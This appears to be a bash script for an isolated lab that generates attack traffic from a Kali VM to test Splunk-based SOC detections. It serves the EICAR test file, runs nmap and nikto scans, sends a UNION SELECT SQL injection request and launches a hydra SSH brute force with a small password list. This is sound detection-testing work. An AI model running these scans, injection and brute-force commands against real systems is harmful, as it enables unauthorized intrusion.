#!/usr/bin/env bash
# Attack scenarios, run from the Kali VM against the target (10.10.10.20).
# ISOLATED LAB ONLY. Never run against systems you do not own.
#
# Usage:  ./run-attacks.sh          full run (scenarios 6, 1, 2, 3, 4, 5)
#         ./run-attacks.sh quick    3-attack demo: EICAR transfer, port scan, file-integrity change
#
# Before the first run, take Kali's NAT adapter down so every packet crosses the sensor's network:
#   sudo ip link set eth0 down ; ip -br a     (eth1 must show 10.10.10.10/24)
#
# Timing: the Splunk saved searches run every minute over the last 2 minutes, so wait about
# 2 minutes after the EICAR transfer before looking at soc_automation.
set -u
MODE="${1:-full}"
TARGET=10.10.10.20
cd "$(dirname "$0")"

# prep (once): wordlist and the standard EICAR antivirus test string (68 bytes, written locally)
[ -f ~/small.txt ] || printf 'admin\n123456\npassword\ntoor\nletmein\n' > ~/small.txt
mkdir -p ~/srv
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > ~/srv/eicar.com
[ "$(wc -c < ~/srv/eicar.com)" -eq 68 ] || { echo "EICAR file is not 68 bytes, stop."; exit 1; }

echo "[6] Malware file transfer: serving EICAR on :8080."
echo "    On the target console run:"
echo "      rm -f /tmp/eicar.com; wget http://10.10.10.10:8080/eicar.com -O /tmp/eicar.com"
echo "    Press Ctrl+C here when the transfer is done."
(cd ~/srv && python3 -m http.server 8080)

if [ "$MODE" = "quick" ]; then
  echo "[1] Port scan";  sudo nmap -sS -p 1-1000 -T4 "$TARGET"
  echo "[5] File integrity: on the target console run:"
  echo "    echo test | sudo tee -a /var/www/html/index.html"
  exit 0
fi

echo "[1] Port scan";            sudo nmap -sS -p 1-5000 -T4 "$TARGET"
echo "[2] Web scan";             nikto -h "http://$TARGET"
echo "[3] SQL injection";        curl -s "http://$TARGET/?id=1%20UNION%20SELECT%201,2" >/dev/null
echo "[4] SSH brute force";      hydra -l testuser -P ~/small.txt "ssh://$TARGET" -t 4
echo "[5] File integrity: on the target console run:"
echo "    echo test | sudo tee -a /var/www/html/index.html"
